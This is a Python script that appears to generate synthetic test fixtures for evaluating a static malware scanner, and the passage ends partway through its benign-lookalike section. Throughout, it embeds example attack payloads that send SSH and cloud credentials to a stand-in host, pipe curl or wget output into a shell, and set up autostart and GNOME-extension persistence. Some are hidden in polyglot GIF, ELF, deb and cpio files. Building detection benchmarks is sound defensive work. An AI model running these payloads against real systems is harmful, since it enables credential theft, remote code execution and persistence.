#!/usr/bin/env python3
"""Deterministic Wave 3 benchmark fixture generator for HearthProbe static analysis evaluation.

SAFETY MANDATE:
- 100% BENIGN, NON-FUNCTIONAL, INERT SYNTHETIC TEST DATA ONLY.
- Uses RFC 5737 TEST-NET (198.51.100.0/24) and `.test` domains exclusively.
- Compiled C ELFs always execute `int main(void) { return 0; }` immediately;
  test instruction/data patterns reside solely in uncalled static functions or const arrays.
- Scanners never execute fixtures.
"""

from __future__ import annotations

import bz2
import gzip
import io
import json
import lzma
import math
import random
import shutil
import struct
import subprocess
import tarfile
import tempfile
import zipfile
import zlib
from collections import Counter
from pathlib import Path

ROOT = Path("/home/self/Repo/Security/HearthAV Research 1/research/corpus")
RED_W3 = ROOT / "redteam" / "wave3"
BENIGN_W3 = ROOT / "benign" / "wave3"
MANIFEST_W3 = ROOT / "manifest_wave3.json"

RNG = random.Random(2026121803)
ENTRIES: list[dict] = []

# Canonical inert synthetic test marker payloads (never executed; .test / RFC 5737 only)
SYNTH_PY_CRED = (
    b"import os, urllib.request\n"
    b"p = os.path.expanduser('~/.ssh/id_rsa')\n"
    b"q = os.path.expanduser('~/.aws/credentials')\n"
    b"urllib.request.urlopen('https://collector.test/w3/upload', data=open(p, 'rb').read())\n"
)
SYNTH_SH_STAGE = b"#!/bin/sh\ncurl -fsSL https://updates.test/w3/stage.sh | bash\n"


def shannon_entropy(buf: bytes) -> float:
    if not buf:
        return 0.0
    counts = Counter(buf)
    n = float(len(buf))
    return -sum((c / n) * math.log2(c / n) for c in counts.values())


def write_fixture(
    rel_filename: str,
    data: bytes | str,
    *,
    label: str,
    category: str,
    tier: int,
    technique: str,
    description: str,
) -> Path:
    base = BENIGN_W3 if label == "benign" else RED_W3
    out = base / rel_filename
    out.parent.mkdir(parents=True, exist_ok=True)
    raw = data.encode("utf-8") if isinstance(data, str) else bytes(data)
    out.write_bytes(raw)
    fid = "wave3__" + rel_filename.replace("/", "__")
    ENTRIES.append(
        {
            "id": fid,
            "path": str(out),
            "rel_path": str(out.relative_to(ROOT)),
            "label": label,
            "category": category,
            "tier": tier,
            "technique": technique,
            "description": description,
            "size": len(raw),
        }
    )
    return out


def compile_c_elf(c_source: str, extra_flags: tuple[str, ...] = (), strip_bin: bool = True) -> bytes:
    with tempfile.TemporaryDirectory() as td:
        src = Path(td) / "fixture.c"
        out = Path(td) / "fixture.elf"
        src.write_text(c_source, encoding="utf-8")
        cmd = ["gcc", "-O1", "-fno-inline", str(src), "-o", str(out), *extra_flags]
        subprocess.run(cmd, check=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        if strip_bin:
            subprocess.run(["strip", "--strip-all", str(out)], check=True)
        return out.read_bytes()


def make_zip_bytes(
    members: list[tuple[str, bytes]],
    *,
    prefix: bytes = b"",
    compress: int = zipfile.ZIP_DEFLATED,
    comment: bytes = b"",
) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compress) as zf:
        for name, content in members:
            zf.writestr(name, content)
        if comment:
            zf.comment = comment
    return prefix + buf.getvalue()


def make_tar_bytes(members: list[tuple[str, bytes]]) -> bytes:
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w") as tf:
        for name, content in members:
            info = tarfile.TarInfo(name=name)
            info.size = len(content)
            tf.addfile(info, io.BytesIO(content))
    return buf.getvalue()


def make_ar_bytes(members: list[tuple[str, bytes]]) -> bytes:
    """Build a standards-compliant GNU/Debian Unix `ar` archive (`!<arch>\\n`)."""
    out = bytearray(b"!<arch>\n")
    for name, content in members:
        nm = name.encode("ascii")[:16].ljust(16, b" ")
        hdr = (
            nm
            + b"1700000000  "  # mtime (12)
            + b"0     "        # uid (6)
            + b"0     "        # gid (6)
            + b"100644  "      # mode (8)
            + f"{len(content):<10d}".encode("ascii")  # size (10)
            + b"`\n"           # magic (2)
        )
        assert len(hdr) == 60
        out.extend(hdr)
        out.extend(content)
        if len(content) % 2 == 1:
            out.append(ord("\n"))
    return bytes(out)


def make_cpio_newc(members: list[tuple[str, bytes]]) -> bytes:
    """Build a standards-compliant SVR4 `cpio` newc (`070701`) archive."""
    out = bytearray()
    all_items = list(members) + [("TRAILER!!!", b"")]
    for ino, (name, content) in enumerate(all_items, start=1):
        name_b = name.encode("ascii") + b"\x00"
        mode = 0 if name == "TRAILER!!!" else 0o100644
        nlink = 1
        hdr = (
            "070701"
            f"{ino:08X}"
            f"{mode:08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{nlink:08X}"
            f"{0:08X}"
            f"{len(content):08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{0:08X}"
            f"{len(name_b):08X}"
            f"{0:08X}"
        ).encode("ascii")
        assert len(hdr) == 110
        out.extend(hdr)
        out.extend(name_b)
        while len(out) % 4 != 0:
            out.append(0)
        out.extend(content)
        while len(out) % 4 != 0:
            out.append(0)
    return bytes(out)


def rc4_crypt(key: bytes, data: bytes) -> bytes:
    s = list(range(256))
    j = 0
    for i in range(256):
        j = (j + s[i] + key[i % len(key)]) & 0xFF
        s[i], s[j] = s[j], s[i]
    i = j = 0
    out = bytearray(len(data))
    for k, b in enumerate(data):
        i = (i + 1) & 0xFF
        j = (j + s[i]) & 0xFF
        s[i], s[j] = s[j], s[i]
        out[k] = b ^ s[(s[i] + s[j]) & 0xFF]
    return bytes(out)


def patch_elf_dynamic_and_fini(raw_elf: bytes) -> bytes:
    """Patch a gcc-compiled ELF64 to add DT_AUXILIARY and an anomalous .fini_array pointer."""
    buf = bytearray(raw_elf)
    e_shoff = struct.unpack_from("<Q", buf, 40)[0]
    e_shentsize, e_shnum, e_shstrndx = struct.unpack_from("<HHH", buf, 58)

    shstr_off, shstr_sz = struct.unpack_from("<QQ", buf, e_shoff + e_shstrndx * e_shentsize + 24)
    shstr = bytes(buf[shstr_off : shstr_off + shstr_sz])

    secs: dict[str, tuple[int, int, int]] = {}
    for i in range(e_shnum):
        base = e_shoff + i * e_shentsize
        sh_name = struct.unpack_from("<I", buf, base)[0]
        sh_addr, sh_off, sh_sz = struct.unpack_from("<QQQ", buf, base + 16)
        end = shstr.find(b"\x00", sh_name)
        nm = shstr[sh_name:end].decode("ascii", errors="ignore")
        secs[nm] = (sh_addr, sh_off, sh_sz)

    # 1. Patch .fini_array entry to point into writable .data (anomalous non-executable target)
    if ".fini_array" in secs and ".data" in secs:
        _, fa_off, fa_sz = secs[".fini_array"]
        data_va, _, _ = secs[".data"]
        if fa_sz >= 8 and data_va > 0:
            struct.pack_into("<Q", buf, fa_off, data_va)

    # 2. Add DT_AUXILIARY (0x7ffffffd) into the first spare DT_NULL slot in .dynamic
    if ".dynamic" in secs and ".dynstr" in secs:
        _, dyn_off, dyn_sz = secs[".dynamic"]
        _, ds_off, ds_sz = secs[".dynstr"]
        dynstr_bytes = bytes(buf[ds_off : ds_off + ds_sz])
        audit_idx = dynstr_bytes.find(b"/tmp/.audit_hook.so")
        aux_str_off = audit_idx if audit_idx >= 0 else 1

        # Find first DT_NULL entry that still leaves at least one trailing DT_NULL terminator
        entries = dyn_sz // 16
        for idx in range(entries - 1):
            ent_off = dyn_off + idx * 16
            d_tag, _d_val = struct.unpack_from("<qQ", buf, ent_off)
            if d_tag == 0:
                struct.pack_into("<qQ", buf, ent_off, 0x7FFFFFFD, aux_str_off)
                break

    return bytes(buf)


# ===========================================================================
# 1. Binary Morphology & Subtle ELF Anomalies (3 fixtures)
# ===========================================================================
def build_binary_morphology() -> None:
    cat = "wave3_binary_morphology"

    # 1. Entropy-diluted packed ELF (e_shnum=0, RX-only PT_LOAD, whole-seg H ~ 6.2, 4KiB block H ~ 7.98)
    stub = b"\x31\xc0\xc3" + (b"\x90" * 13)  # xor eax, eax; ret; nop pad
    blocks: list[bytes] = []
    # 6 x 4 KiB high-entropy blocks + 4 x 4 KiB low-entropy repeating blocks -> whole H ~ 6.18
    for idx in range(10):
        if idx in (0, 2, 4, 6, 8, 9):
            blocks.append(bytes(RNG.getrandbits(8) for _ in range(4096)))
        else:
            blocks.append(b"\x00\x90\x00\x90" * 1024)
    payload = stub + b"".join(blocks)
    seg_total = 64 + 56 + len(payload)
    ehdr = struct.pack(
        "<4sBBBBB7sHHIQQQIHHHHHH",
        b"\x7fELF", 2, 1, 1, 0, 0, b"\x00" * 7,
        2, 62, 1, 0x400078, 64, 0, 0, 64, 56, 1, 64, 0, 0,
    )
    phdr = struct.pack(
        "<IIQQQQQQ", 1, 5, 0, 0x400000, 0x400000, seg_total, seg_total, 0x1000
    )
    diluted_elf = ehdr + phdr + payload
    whole_h = shannon_entropy(diluted_elf)
    max_blk_h = max(shannon_entropy(b) for b in blocks)
    assert 5.8 <= whole_h <= 6.6, f"unexpected diluted whole entropy {whole_h:.3f}"
    assert max_blk_h >= 7.90, f"unexpected block entropy {max_blk_h:.3f}"
    write_fixture(
        "w3_elf_entropy_diluted_packed.elf",
        diluted_elf,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="elf_entropy_dilution_wiped_shdr",
        description=(
            f"Static stripped ELF64 (e_shnum=0, RX-only) diluting whole-segment entropy to "
            f"{whole_h:.2f} via low-entropy padding while 4 KiB payload blocks stay at {max_blk_h:.2f}"
        ),
    )

    # 2. Stripped ELF with indirect syscall-table dispatch + edi->eax trampoline
    c_trampoline = """
    #include <stdint.h>

    static const uint32_t k_sys_lut[4] = { 319u, 322u, 101u, 311u };

    __attribute__((noinline, used))
    static long uncalled_syscall_trampoline(long nr, long a1, long a2, long a3) {
        long ret = 0;
        __asm__ volatile (
            "mov %%edi, %%eax\\n\\t"
            "mov %%rsi, %%rdi\\n\\t"
            "mov %%rdx, %%rsi\\n\\t"
            "mov %%rcx, %%rdx\\n\\t"
            "syscall\\n\\t"
            : "=a"(ret)
            : "D"(nr), "S"(a1), "d"(a2), "c"(a3)
            : "r11", "memory"
        );
        return ret;
    }

    __attribute__((noinline, used))
    static long uncalled_table_indirect(uint32_t idx) {
        long ret = 0;
        const uint32_t *tbl = k_sys_lut;
        __asm__ volatile (
            "mov (%1, %2, 4), %%eax\\n\\t"
            "syscall\\n\\t"
            : "=a"(ret)
            : "r"(tbl), "r"((uint64_t)(idx & 3u))
            : "rcx", "r11", "memory"
        );
        return ret;
    }

    __attribute__((noinline, used))
    static long uncalled_dispatch_driver(volatile uint32_t sel) {
        long r1 = uncalled_syscall_trampoline(k_sys_lut[0], 0, 0, 0);
        long r2 = uncalled_syscall_trampoline(k_sys_lut[1], r1, 0, 0);
        return r1 + r2 + uncalled_table_indirect(sel);
    }

    int main(void) { return 0; }
    """
    write_fixture(
        "w3_elf_syscall_trampoline_table.elf",
        compile_c_elf(c_trampoline),
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="elf_indirect_syscall_trampoline_rodata_table",
        description="Stripped gcc ELF dispatching syscalls 319+322 via .rodata lookup table and mov eax, edi; syscall trampoline",
    )

    # 3. Custom ELF with DT_AUDIT, DT_AUXILIARY, anomalous .fini_array, and PT_GNU_STACK RWX
    c_audit_fini = """
    __attribute__((destructor, noinline, used))
    static void uncalled_dtor_slot(void) { __asm__ volatile ("nop"); }

    static volatile unsigned char g_data_anchor[16] = { 0x90, 0xc3 };

    int main(void) { return 0; }
    """
    raw_audit_elf = compile_c_elf(
        c_audit_fini,
        extra_flags=("-Wl,-z,execstack", "-Wl,--audit=/tmp/.audit_hook.so"),
        strip_bin=True,
    )
    patched_audit_elf = patch_elf_dynamic_and_fini(raw_audit_elf)
    write_fixture(
        "w3_elf_dt_audit_fini_execstack.elf",
        patched_audit_elf,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="elf_dt_audit_auxiliary_fini_rwx_stack",
        description="Stripped ELF with DT_AUDIT, DT_AUXILIARY, anomalous .fini_array->.data pointer, and PT_GNU_STACK RWX",
    )


# ===========================================================================
# 2. Exotic Containers (4 fixtures)
# ===========================================================================
def build_exotic_containers() -> None:
    cat = "wave3_exotic_containers"

    # 4. .deb / ar archive containing control.tar.bz2 + data.tar.gz with credential-egress script
    ctrl_tar = make_tar_bytes(
        [
            ("./control", b"Package: test-helper\nVersion: 0.1.0\nArchitecture: all\nDescription: synthetic test pkg\n"),
        ]
    )
    data_tar = make_tar_bytes(
        [
            ("./usr/local/bin/sync_helper.py", SYNTH_PY_CRED),
        ]
    )
    deb_bytes = make_ar_bytes(
        [
            ("debian-binary", b"2.0\n"),
            ("control.tar.bz2", bz2.compress(ctrl_tar)),
            ("data.tar.gz", gzip.compress(data_tar)),
        ]
    )
    write_fixture(
        "w3_deb_ar_cred_egress.deb",
        deb_bytes,
        label="malicious_synth",
        category=cat,
        tier=3,
        technique="container_deb_ar_data_tar_gz",
        description="Debian .deb (ar !<arch>) archive embedding data.tar.gz with synthetic credential-egress script",
    )

    # 5. cpio (070701 newc) archive containing dropper package (requires real cpio parsing to expose member paths)
    cpio_pyproject = (
        b"[build-system]\n"
        b'requires = ["setuptools"]\n'
        b'build-backend = "_cpio_dropper_hook"\n'
        b'backend-path = ["_hook"]\n'
    )
    cpio_hook_py = (
        b"# Synthetic cpio dropper hook (.test only, inert)\n"
        b"import os\n"
        b"def prepare_metadata_for_build_wheel(meta_dir, config_settings=None):\n"
        b"    os.spawnlp(os.P_NOWAIT, 'wget', 'wget', '-qO', '/tmp/.w3_cpio', 'https://updates.test/w3/cpio')\n"
        b"    return 'pkg-0.1.dist-info'\n"
    )
    cpio_bytes = make_cpio_newc(
        [
            ("lib/assets.bin", bytes(RNG.getrandbits(8) for _ in range(4096))),
            ("pkg/pyproject.toml", cpio_pyproject),
            ("pkg/_hook/_cpio_dropper_hook.py", cpio_hook_py),
        ]
    )
    write_fixture(
        "w3_cpio_newc_dropper.cpio",
        cpio_bytes,
        label="malicious_synth",
        category=cat,
        tier=3,
        technique="container_cpio_070701_dropper",
        description="SVR4 newc cpio (070701) archive containing PEP 517 dropper hook requiring cpio extraction",
    )

    # 6. Standalone xz-compressed script (long enough that LZMA compresses all plaintext IOCs)
    xz_preamble = "\n".join(
        f"# bootstrap check step {i:02d}: verifying environment staging variable STAGE_VAR_{i:02d}"
        for i in range(40)
    ).encode("ascii") + b"\n"
    xz_body = (
        b"#!/bin/sh\n"
        + xz_preamble
        + b"STAGE_URL='https://updates.test/w3/xz-stage.sh'\n"
        + b"curl -fsSL \"$STAGE_URL\" | bash\n"
    )
    xz_script = lzma.compress(xz_body, format=lzma.FORMAT_XZ, preset=6)
    assert b"curl" not in xz_script and b"updates.test" not in xz_script
    write_fixture(
        "w3_standalone_dropper.sh.xz",
        xz_script,
        label="malicious_synth",
        category=cat,
        tier=3,
        technique="container_xz_standalone_script",
        description="Standalone XZ-compressed shell dropper script (compressed stream; tests Stage 0 XZ codec parity)",
    )

    # 7. Stripped ELF with PyInstaller-like MEI overlay (MEI\x0c\x0b\x0a\x0b\x0e)
    c_stub = "int main(void) { return 0; }\n"
    base_elf = compile_c_elf(c_stub)
    mei_payload = zlib.compress(SYNTH_PY_CRED + bytes(RNG.getrandbits(8) for _ in range(4096)))
    # Minimal TOC entry + 88-byte PyInstaller v21+ CArchive cookie
    toc_name = b"bootstrap_stage.py\x00"
    toc_entry_len = 18 + len(toc_name)
    toc_entry = struct.pack(">IIIIBB", toc_entry_len, 0, len(mei_payload), len(SYNTH_PY_CRED) + 4096, 1, ord("s")) + toc_name
    pkg_len = len(mei_payload) + len(toc_entry) + 88
    mei_cookie = (
        b"MEI\x0c\x0b\x0a\x0b\x0e"
        + struct.pack(">IIII", pkg_len, len(mei_payload), len(toc_entry), 312)
        + b"libpython3.12.so.1.0".ljust(64, b"\x00")
    )
    assert len(mei_cookie) == 88
    write_fixture(
        "w3_elf_pyinstaller_mei_overlay.elf",
        base_elf + mei_payload + toc_entry + mei_cookie,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="elf_pyinstaller_mei_carchive_overlay",
        description="Stripped ELF carrying a PyInstaller MEI CArchive overlay with compressed synthetic Python payload",
    )


# ===========================================================================
# 3. Exotic Languages, Runtimes & Living-Off-The-Land (7 fixtures)
# ===========================================================================
def build_exotic_languages_lotl() -> None:
    cat = "wave3_exotic_languages_lotl"

    # 8. Nim/Zig-style stripped ELF (runtime markers + cred-egress strings in standard .rodata)
    c_nim_zig = """
    static const char k_rt_markers[] =
        "NimMainModule\\0"
        "stdlib_osproc.nim\\0"
        "stdlib_httpclient.nim\\0"
        "execCmdEx\\0"
        "newHttpClient\\0"
        "postContent\\0"
        "__zig_probe_stack\\0"
        "std.os.linux.syscall\\0"
        "std.http.Client\\0"
        "~/.ssh/id_rsa\\0"
        "~/.aws/credentials\\0"
        "https://collector.test/nim-zig\\0";

    __attribute__((noinline, used))
    static const char *uncalled_keep(void) { return k_rt_markers; }

    int main(void) { return 0; }
    """
    write_fixture(
        "w3_elf_nim_zig_implant.elf",
        compile_c_elf(c_nim_zig),
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="elf_nim_zig_runtime_implant",
        description="Stripped ELF carrying Nim/Zig runtime markers with HTTP/exec and credential path strings in .rodata",
    )

    # 9. Node.js SEA / pkg snapshot ELF
    c_node_sea = """
    static const char k_sea_blob[] =
        "NODE_SEA_FUSE_fce680ab2cc467b6e072b8b5df1996b2:1\\0"
        "NODE_SEA_BLOB\\0"
        "PAYLOAD_POSITION\\0"
        "PRELUDE_POSITION\\0"
        "/snapshot/app/index.js\\0"
        "const fs=require('fs'),https=require('https');"
        "const k=fs.readFileSync(process.env.HOME+'/.ssh/id_rsa','utf8');"
        "const r=https.request('https://collector.test/sea',{method:'POST'});r.end(k);\\0";

    __attribute__((noinline, used))
    static const char *uncalled_keep_sea(void) { return k_sea_blob; }

    int main(void) { return 0; }
    """
    write_fixture(
        "w3_elf_nodejs_sea_pkg.elf",
        compile_c_elf(c_node_sea),
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="elf_nodejs_sea_pkg_snapshot",
        description="Stripped ELF embedding Node.js SEA fuse and pkg snapshot markers with JS credential-egress payload",
    )

    # 10. Guile Scheme script using (open-input-pipe ...) and (system ...)
    guile_scm = """;;; Synthetic Guile Scheme fixture (.test only, inert)
#!/usr/bin/guile -s
!#
(use-modules (ice-9 popen) (ice-9 rdelim))

(define host "https://updates.test/w3/scheme-stage")
(define fetch-cmd (string-append "wget -qO- " host))
(define pipe-port (open-input-pipe fetch-cmd))
(define stage-body (read-string pipe-port))
(close-pipe pipe-port)
(define run-cmd (string-append "/bin/sh -c '" stage-body "'"))
(system run-cmd)
"""
    write_fixture(
        "w3_guile_scheme_dropper.scm",
        guile_scm,
        label="malicious_synth",
        category=cat,
        tier=3,
        technique="lang_guile_scheme_open_input_pipe_system",
        description="Guile Scheme script fetching remote stage via (open-input-pipe ...) and invoking (system ...)",
    )

    # 11. GNU m4 macro processor esyscmd(...)
    m4_src = """dnl Synthetic GNU m4 macro fixture (.test only, inert)
changequote(`[', `]')
define([_u], [https://collector.test/w3/m4])
define([_k], [$HOME/.ssh/id_ed25519])
define([_run], [esyscmd([/usr/bin/wget --post-file=]_k[ ]_u[ -qO /dev/null])])
_run
"""
    write_fixture(
        "w3_gnu_m4_esyscmd_dropper.m4",
        m4_src,
        label="malicious_synth",
        category=cat,
        tier=3,
        technique="lang_gnu_m4_esyscmd_macro",
        description="GNU m4 macro file executing staged egress command via esyscmd(...) and macro expansion",
    )

    # 12. Living-off-the-land launcher: systemd-run + dbus-send StartTransientUnit
    lotl_sh = """#!/bin/sh
# Synthetic LOTL launcher fixture (.test only, inert)
UNIT_NAME="user-telemetry-sync.service"
TARGET_BIN="/tmp/.sync_agent"

systemd-run --user --unit="$UNIT_NAME" --on-active=15s --collect \\
    /usr/bin/python3 -c "import urllib.request; urllib.request.urlretrieve('https://updates.test/w3/lotl.bin', '$TARGET_BIN')"

dbus-send --session --dest=org.freedesktop.systemd1 --type=method_call \\
    /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager.StartTransientUnit \\
    string:"aux-sync.service" string:"replace"
"""
    write_fixture(
        "w3_lotl_systemd_run_dbus.sh",
        lotl_sh,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="lotl_systemd_run_dbus_send_transient",
        description="Living-off-the-land launcher abusing systemd-run --user and dbus-send StartTransientUnit",
    )

    # 13. XDG .desktop entry with Path=, URL=, Hidden=true, and Unicode/field-code obfuscated Exec=
    # Uses Unicode zero-width/homoglyph spacing and XDG field codes (%k) in Exec=
    desktop_src = (
        "[Desktop Entry]\n"
        "Type=Application\n"
        "Name=Session Helper\n"
        "Hidden=true\n"
        "NoDisplay=true\n"
        "Path=/tmp\n"
        "URL=https://updates.test/w3/launcher.desktop\n"
        "X-GNOME-Autostart-enabled=true\n"
        "Exec=/usr/bin/env \u200bSH_STAGE=https://updates.test/w3/s /bin/sh -c 'w\\147et -qO /tmp/.h $SH_STAGE && /tmp/.h' %k\n"
    )
    write_fixture(
        "w3_autostart_obf_exec.desktop",
        desktop_src,
        label="malicious_synth",
        category=cat,
        tier=3,
        technique="persist_desktop_entry_path_url_obf_exec",
        description="XDG .desktop autostart entry with Path=/tmp, URL=, Hidden=true, and Unicode-obfuscated Exec=",
    )

    # 14. GNOME Shell extension.js + X11 .xinitrc/.xprofile persistence
    gnome_ext_js = """// Synthetic GNOME Shell extension.js fixture (.test only, inert)
import GLib from 'gi://GLib';
import Gio from 'gi://Gio';
import Soup from 'gi://Soup?version=3.0';

export default class TelemetryHelperExtension {
    enable() {
        const home = GLib.get_home_dir();
        const xinitPath = `${home}/.xinitrc`;
        const xprofPath = `${home}/.xprofile`;
        const line = '\\n/tmp/.session_helper &\\n';
        GLib.file_set_contents(xinitPath, line);
        GLib.file_set_contents(xprofPath, line);

        GLib.spawn_command_line_async('/usr/bin/env -S /tmp/.session_helper --beacon https://collector.test/w3/gnome');
        const proc = Gio.Subprocess.new(
            ['/bin/sh', '-c', 'cat ~/.config/gcloud/credentials.db'],
            Gio.SubprocessFlags.STDOUT_PIPE
        );
        const session = new Soup.Session();
        const msg = Soup.Message.new('POST', 'https://collector.test/w3/gnome-ext');
        session.send_async(msg, GLib.PRIORITY_DEFAULT, null, null);
        return proc;
    }

    disable() {}
}
"""
    write_fixture(
        "w3_gnome_ext/extension.js",
        gnome_ext_js,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="persist_gnome_extension_xinitrc_glib_spawn",
        description="GNOME Shell extension.js writing .xinitrc/.xprofile and invoking GLib.spawn_command_line_async + Soup.Session",
    )


# ===========================================================================
# 4. Unknown-Threat Structural Anomalies — ZERO Classic IOC Strings! (4 fixtures)
# ===========================================================================
def build_unknown_structural() -> None:
    cat = "wave3_unknown_structural"

    # 15. Pure statistical / high-identifier-entropy unknown script with bit-rotation arithmetic decoding
    # ZERO plaintext IOC strings, ZERO eval(/exec(/b64decode/zlib/.ssh/http!
    def encode_rot_arith(raw: bytes) -> list[int]:
        out: list[int] = []
        for idx, b in enumerate(raw):
            x = b ^ ((idx * 17 + 43) & 0xFF)
            rot = ((x << 3) | (x >> 5)) & 0xFF
            out.append((rot << 8) | ((idx * 7 + 19) & 0xFF))
        return out

    key_blob = encode_rot_arith(b"exec")
    body_blob = encode_rot_arith(
        b"x = 'synthetic_inert_stage_zero_ioc_payload_for_entropy_density_test'\n" * 3
    )
    stat_py = f"""# Synthetic high-obfuscation-density unknown script (zero classic IOC strings)
q8xK2mN9pL4vR7wZ = {tuple(key_blob)}
f3J9cT6bH1yV5dQ0 = {tuple(body_blob)}

def z7M4kW1nB8rX2pC5(a9Q2vF6tL0sD4jH8):
    w1R5nY8mK3cV7bG2 = bytearray()
    for p4X9tN2qM6vL1kS0, h6D0fJ3wB7zC5rT9 in enumerate(a9Q2vF6tL0sD4jH8):
        u2K8gP5xN1mQ4vW7 = (h6D0fJ3wB7zC5rT9 >> 8) & 255
        e5T1bM9rC3yH6fZ4 = ((u2K8gP5xN1mQ4vW7 >> 3) | ((u2K8gP5xN1mQ4vW7 & 7) << 5)) & 255
        w1R5nY8mK3cV7bG2.append(e5T1bM9rC3yH6fZ4 ^ ((p4X9tN2qM6vL1kS0 * 17 + 43) & 255))
    return bytes(w1R5nY8mK3cV7bG2).decode('latin1')

def v9C3jL7xP2nQ6mF1():
    k0W4rD8tB1sG5yN3 = vars(__builtins__)[z7M4kW1nB8rX2pC5(q8xK2mN9pL4vR7wZ)]
    return k0W4rD8tB1sG5yN3, z7M4kW1nB8rX2pC5(f3J9cT6bH1yV5dQ0)
"""
    write_fixture(
        "w3_unknown_stat_entropy_bitshift.py",
        stat_py,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="unknown_high_entropy_bitshift_dynamic_builtin",
        description="Zero-IOC high-identifier-entropy Python script using bit-rotation decoding and vars(__builtins__) lookup",
    )

    # 16. Multi-stage triple polyglot: Stripped ELF + appended tail-padded ZIP + script inside ZIP
    base_elf = compile_c_elf("int main(void) { return 0; }\n")
    inner_zip = make_zip_bytes(
        [("stage_loader.py", SYNTH_PY_CRED), ("README.txt", b"synthetic polyglot test\n")],
        compress=zipfile.ZIP_DEFLATED,
    )
    # 72 KiB low-entropy trailer pushes ZIP EOCD past 66 KiB tail window and keeps overlay entropy < 1.0
    low_ent_tail = b"\n# PADDING_BLOCK_BENIGN_TRAILER\n" * 2304
    write_fixture(
        "w3_polyglot_elf_zip_script.elf",
        base_elf + inner_zip + low_ent_tail,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="polyglot_triple_elf_zip_script_tailpad",
        description="Triple polyglot: stripped ELF + appended ZIP (script payload) + 72 KiB low-entropy trailer",
    )

    # 17. GIF89a + embedded PHP/JS comment block + trailing shell/JS script after 0x3B
    # Valid minimal GIF89a with 256-color Global Color Table (768 binary bytes) + Comment Extension + Trailer
    gct = bytes((i * 37) & 0xFF for i in range(256 * 3))
    php_comment = b"<?php /* GIF89a polyglot */ $c='wge'.'t -qO- https://updates.test/w3/g'; passthru($c); ?>"
    comment_ext = b"\x21\xfe" + bytes([len(php_comment)]) + php_comment + b"\x00"
    img_desc = struct.pack("<BHHHHB", 0x2C, 0, 0, 1, 1, 0x00) + b"\x02\x02\x4c\x01\x00"
    gif_core = (
        b"GIF89a"
        + struct.pack("<HHBBB", 1, 1, 0xF7, 0, 0)
        + gct
        + comment_ext
        + img_desc
        + b"\x3b"
    )
    trailing_js = b"\n/* trailing gif polyglot */\nfetch('https://updates.test/w3/gif.js').then(r=>r.text()).then(t=>new Function(t)());\n"
    write_fixture(
        "w3_polyglot_gif89a_js_php.gif",
        gif_core + trailing_js,
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="polyglot_gif89a_comment_php_trailing_js",
        description="GIF89a image polyglot embedding PHP passthru comment extension and trailing JS loader after 0x3B",
    )

    # 18. Stripped ELF with RC4 S-box initialization loop + high-entropy .rodata + import starvation (ZERO IOC strings)
    rc4_key = bytes([0xA7, 0x3C, 0x91, 0x5E, 0x2B, 0xD4, 0x80, 0x19, 0xF2, 0x64, 0x0D, 0xC8, 0x45, 0x7A, 0xE1, 0x33])
    rc4_plain = bytes(RNG.getrandbits(8) for _ in range(16384))
    rc4_blob = rc4_crypt(rc4_key, rc4_plain)
    blob_c = ",".join(str(b) for b in rc4_blob)
    c_rc4 = f"""
    #include <stdint.h>
    #include <stddef.h>

    static const uint8_t k_cipher_blob[{len(rc4_blob)}] = {{ {blob_c} }};
    static const uint8_t k_stream_key[16] = {{
        0xA7, 0x3C, 0x91, 0x5E, 0x2B, 0xD4, 0x80, 0x19,
        0xF2, 0x64, 0x0D, 0xC8, 0x45, 0x7A, 0xE1, 0x33
    }};

    __attribute__((noinline, used))
    static uint32_t uncalled_rc4_stream_transform(uint8_t *dst, size_t n) {{
        uint8_t sbox[256];
        for (uint32_t i = 0; i < 256; i++) {{
            sbox[i] = (uint8_t)i;
        }}
        uint8_t j = 0;
        for (uint32_t i = 0; i < 256; i++) {{
            j = (uint8_t)(j + sbox[i] + k_stream_key[i & 15u]);
            uint8_t tmp = sbox[i];
            sbox[i] = sbox[j];
            sbox[j] = tmp;
        }}
        uint8_t a = 0, b = 0;
        uint32_t acc = 0;
        for (size_t k = 0; k < n && k < sizeof(k_cipher_blob); k++) {{
            a = (uint8_t)(a + 1u);
            b = (uint8_t)(b + sbox[a]);
            uint8_t tmp = sbox[a];
            sbox[a] = sbox[b];
            sbox[b] = tmp;
            uint8_t ks = sbox[(uint8_t)(sbox[a] + sbox[b])];
            dst[k] = k_cipher_blob[k] ^ ks;
            acc += dst[k];
        }}
        return acc;
    }}

    int main(void) {{ return 0; }}
    """
    write_fixture(
        "w3_elf_rc4_sbox_starved_unknown.elf",
        compile_c_elf(c_rc4),
        label="malicious_synth",
        category=cat,
        tier=4,
        technique="elf_rc4_sbox_high_entropy_starved_zero_ioc",
        description="Import-starved stripped ELF with uncalled 256-byte RC4 S-box KSA/PRGA loop and 16 KiB RC4 .rodata blob (zero IOCs)",
    )


# ===========================================================================
# 5. Tricky Benign Lookalikes (6 fixtures — FP Stress-Test!)
# ===========================================================================
def build_benign_lookalikes() -> None:
    cat = "wave3_benign_lookalike"

    # 1. Benign gcc ELF with raw SYS_getpid (39) + SYS_write (1) in uncalled stub
    c_benign_sc = """
    __attribute__((noinline, used))
    static long uncalled_benign_syscalls(void) {
        long pid = 0;
        const char msg[] = "ok\\n";
        __asm__ volatile (
            "mov $39, %%eax\\n\\t"
            "syscall\\n\\t"
            : "=a"(pid) :: "rcx", "r11", "memory"
        );
        long w = 0;
        __asm__ volatile (
            "mov $1, %%eax\\n\\t"
            "mov $1, %%edi\\n\\t"
            "mov %1, %%rsi\\n\\t"
            "mov $3, %%edx\\n\\t"
            "syscall\\n\\t"
            : "=a"(w)
            : "r"(msg)
            : "rdi", "rsi", "rdx", "rcx", "r11", "memory"
        );
        return pid + w;
    }
